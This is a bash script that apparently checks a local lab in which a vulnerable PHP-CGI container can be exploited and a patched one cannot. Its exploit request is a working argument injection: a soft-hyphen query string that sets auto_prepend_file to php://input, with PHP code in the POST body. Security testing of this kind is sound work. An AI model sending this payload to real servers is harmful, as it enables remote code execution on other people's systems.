#!/bin/bash
# =============================================================================
# PHP2Shell Lab Verification Script
# Tests that the vulnerable container is exploitable and patched is not.
# =============================================================================

set -euo pipefail

VULN_URL="http://localhost:8080"
PATCH_URL="http://localhost:8081"
PROBE='<?php echo "P2S_" . md5("php2shell") . "_S2P"; ?>'
MARKER="P2S_c68df8747e34710a0a2a943a90306e73_S2P"
PASS=0
FAIL=0

check() {
    local label="$1" ok="$2"
    if [ "$ok" = "true" ]; then
        echo "  [PASS] $label"
        ((PASS++))
    else
        echo "  [FAIL] $label"
        ((FAIL++))
    fi
}

echo "=============================="
echo " PHP2Shell Lab Verification"
echo "=============================="
echo ""

# --- Vulnerable container ---
echo "[*] Testing vulnerable container ($VULN_URL) ..."

RESP=$(curl -sf "$VULN_URL/hello.php" 2>/dev/null || echo "")
check "Vulnerable: HTTP reachable" "$([ -n "$RESP" ] && echo true || echo false)"
check "Vulnerable: PHP-CGI responding" "$(echo "$RESP" | grep -q 'Hello from PHP-CGI' && echo true || echo false)"

VULN_VER=$(echo "$RESP" | grep -oP '[\d]+\.[\d]+\.[\d]+' | head -1 || echo "")
check "Vulnerable: PHP version ($VULN_VER)" "$([ -n "$VULN_VER" ] && echo true || echo false)"

EXPLOIT_RESP=$(curl -sf -X POST \
    "$VULN_URL/hello.php?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input" \
    -d "$PROBE" 2>/dev/null || echo "")
check "Vulnerable: Exploit probe succeeds" "$(echo "$EXPLOIT_RESP" | grep -q "$MARKER" && echo true || echo false)"

echo ""

# --- Patched container ---
echo "[*] Testing patched container ($PATCH_URL) ..."

RESP=$(curl -sf "$PATCH_URL/hello.php" 2>/dev/null || echo "")
check "Patched: HTTP reachable" "$([ -n "$RESP" ] && echo true || echo false)"
check "Patched: PHP-CGI responding" "$(echo "$RESP" | grep -q 'Hello from PHP-CGI' && echo true || echo false)"

PATCH_VER=$(echo "$RESP" | grep -oP '[\d]+\.[\d]+\.[\d]+' | head -1 || echo "")
check "Patched: PHP version ($PATCH_VER)" "$([ -n "$PATCH_VER" ] && echo true || echo false)"

EXPLOIT_RESP=$(curl -sf -X POST \
    "$PATCH_URL/hello.php?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input" \
    -d "$PROBE" 2>/dev/null || echo "")
check "Patched: Exploit probe blocked" "$(echo "$EXPLOIT_RESP" | grep -q "$MARKER" && echo false || echo true)"

echo ""
echo "=============================="
echo " Results: $PASS passed, $FAIL failed"
echo "=============================="

[ "$FAIL" -eq 0 ] && exit 0 || exit 1
